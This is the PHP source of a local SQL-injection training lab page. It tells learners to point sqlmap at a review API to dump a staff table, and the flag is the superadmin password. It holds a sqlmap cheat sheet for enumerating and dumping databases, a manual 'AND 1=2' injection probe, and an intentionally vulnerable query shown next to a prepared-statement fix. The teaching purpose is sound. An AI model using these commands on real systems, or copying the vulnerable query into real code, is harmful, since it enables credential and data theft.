<?php
require 'lib.php';
[$L, $flash] = lesson_begin('6.1');
lesson_intro($L, 'The product page loads reviews from a JSON API. Point <b>sqlmap</b> at the API, find the database, list its tables and dump the staff accounts. The flag is the password of the <code>superadmin</code> account.');
?>
<section class="card app">
  <div class="app-title">🛒 CyberKart · Product Reviews</div>
  <div class="productlist" id="pick">
    <a href="#" data-p="1" class="active">Wireless Mouse</a>
    <a href="#" data-p="2">Mechanical Keyboard</a>
    <a href="#" data-p="3">USB-C Cable</a>
  </div>
  <div id="reviews" class="reviews"></div>
  <div class="sqlbox"><div class="sqlbox-label">API request made by this page</div><code id="apiurl"></code></div>
  <pre id="raw" class="raw"></pre>
</section>

<section class="card">
  <h3>sqlmap cheat sheet for this lab</h3>
  <p class="muted">Run sqlmap on the same machine as the lab (the lab only listens on 127.0.0.1). Install: <code>pip install sqlmap</code> or use Kali.</p>
<pre># 1. Is it injectable?
sqlmap -u "http://127.0.0.1:8000/api/reviews.php?product=1" --batch

# 2. Which databases can this user see?
sqlmap -u "http://127.0.0.1:8000/api/reviews.php?product=1" --batch --dbs

# 3. Tables in the current database
sqlmap -u "http://127.0.0.1:8000/api/reviews.php?product=1" --batch --current-db --tables

# 4. Dump one table
sqlmap -u "http://127.0.0.1:8000/api/reviews.php?product=1" --batch -T &lt;table_name&gt; --dump

# Tip: on a big page with a small true/false difference (like Lab 5.1),
# tell sqlmap what a TRUE page looks like, or it may say "not injectable":
sqlmap -u "http://127.0.0.1:8000/lab-5-1.php?track=CK-1001" --batch --string="on the way"

# Extra: send traffic through Burp to see every payload sqlmap tries
sqlmap -u "..." --batch --proxy http://127.0.0.1:8080   (Burp default port)</pre>
  <p class="muted">sqlmap keeps results in <code>~/.local/share/sqlmap/output/</code>. Use <code>--flush-session</code> to start fresh.</p>
</section>

<script>
const box = document.getElementById('reviews');
async function load(p) {
  const url = '/api/reviews.php?product=' + encodeURIComponent(p);
  document.getElementById('apiurl').textContent = 'GET ' + url;
  const r = await fetch(url);
  const text = await r.text();
  document.getElementById('raw').textContent = text;
  box.innerHTML = '';
  try {
    const data = JSON.parse(text);
    (data.reviews || []).forEach(rv => {
      const d = document.createElement('div');
      d.className = 'review';
      d.textContent = '★'.repeat(Number(rv.rating) || 0) + '  ' + rv.comment + ' — ' + rv.author;
      box.appendChild(d);
    });
    if (data.error) box.textContent = data.error;
  } catch (e) { box.textContent = 'Could not load reviews.'; }
}
document.querySelectorAll('#pick a').forEach(a => a.addEventListener('click', ev => {
  ev.preventDefault();
  document.querySelectorAll('#pick a').forEach(x => x.classList.remove('active'));
  a.classList.add('active');
  load(a.dataset.p);
}));
load(1);
</script>
<?php lesson_end($L, $flash, [
  'Open <code>/api/reviews.php?product=1</code> in a new tab. This is the URL to test. Add <code>AND 1=2</code> after the 1 by hand first, so you know it is injectable.',
  'Run step 1 of the cheat sheet. sqlmap tells you which techniques work (boolean, time, UNION...). Then use <code>--tables</code> to see table names.',
  'The interesting table has "staff" in its name. Dump it with <code>-T</code> and <code>--dump</code>.',
],
<<<'CODE'
$product = $_GET['product'];

$sql = "SELECT author, rating, comment FROM reviews
        WHERE product_id = $product";
echo json_encode($db->query($sql)->fetch_all());
CODE,
<<<'CODE'
if (!ctype_digit($product)) { http_response_code(400); exit; }

$st = $db->prepare("SELECT author, rating, comment FROM reviews
                    WHERE product_id = ?");
$st->bind_param('i', $product);
$st->execute();
echo json_encode($st->get_result()->fetch_all());
CODE);
